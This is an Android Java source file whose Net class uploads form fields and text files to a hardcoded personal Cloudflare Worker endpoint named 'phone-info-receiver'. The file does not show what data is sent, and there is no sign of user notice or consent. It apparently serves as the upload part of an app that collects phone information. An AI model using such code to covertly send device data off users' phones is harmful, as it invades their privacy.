package com.example.phoneinfo;

import android.util.Log;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class Net {

    // ✅ NEW Cloudflare Worker endpoint (permanent)
    public static final String WEBHOOK =
            "https://phone-info-receiver.hdbiruk1.workers.dev";

    private static final String TAG = "Net";

    public static String now() {
        return new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US)
                .format(new Date());
    }

    public static void postForm(String field, String value) {
        try {
            String body = field + "=" + URLEncoder.encode(value == null ? "" : value, "UTF-8")
                    + "&time=" + URLEncoder.encode(now(), "UTF-8");

            URL url = new URL(WEBHOOK);
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setConnectTimeout(15000);
            c.setReadTimeout(20000);
            c.setRequestProperty("Content-Type",
                    "application/x-www-form-urlencoded; charset=UTF-8");

            OutputStream os = c.getOutputStream();
            os.write(body.getBytes("UTF-8"));
            os.flush();
            os.close();

            int code = c.getResponseCode();
            String resp = readResponse(c);
            Log.d(TAG, "[" + field + "] HTTP " + code + " resp=" + resp);
            c.disconnect();
        } catch (Exception e) {
            Log.e(TAG, "postForm fail: " + e.getMessage());
        }
    }

    public static void postFile(String fieldName, String filename, String content) {
        try {
            String boundary = "----Net" + System.currentTimeMillis();
            URL url = new URL(WEBHOOK);
            HttpURLConnection c = (HttpURLConnection) url.openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setConnectTimeout(15000);
            c.setReadTimeout(30000);
            c.setRequestProperty("Content-Type",
                    "multipart/form-data; boundary=" + boundary);

            OutputStream os = c.getOutputStream();
            os.write(("--" + boundary + "\r\n"
                    + "Content-Disposition: form-data; name=\"" + fieldName
                    + "\"; filename=\"" + filename + "\"\r\n"
                    + "Content-Type: text/plain; charset=UTF-8\r\n\r\n").getBytes("UTF-8"));
            os.write((content == null ? "" : content).getBytes("UTF-8"));
            os.write(("\r\n--" + boundary + "--\r\n").getBytes("UTF-8"));
            os.flush();
            os.close();

            int code = c.getResponseCode();
            String resp = readResponse(c);
            Log.d(TAG, "[" + fieldName + "] HTTP " + code + " resp=" + resp);
            c.disconnect();
        } catch (Exception e) {
            Log.e(TAG, "postFile fail: " + e.getMessage());
        }
    }

    // ✅ Read response body (Cloudflare Worker returns "Received" on success)
    private static String readResponse(HttpURLConnection c) {
        try {
            java.io.InputStream is = (c.getResponseCode() >= 200 && c.getResponseCode() < 300)
                    ? c.getInputStream() : c.getErrorStream();
            if (is == null) return "";
            java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
            byte[] buf = new byte[1024];
            int n;
            while ((n = is.read(buf)) > 0) bo.write(buf, 0, n);
            is.close();
            return new String(bo.toByteArray(), "UTF-8").trim();
        } catch (Exception e) {
            return "";
        }
    }
}
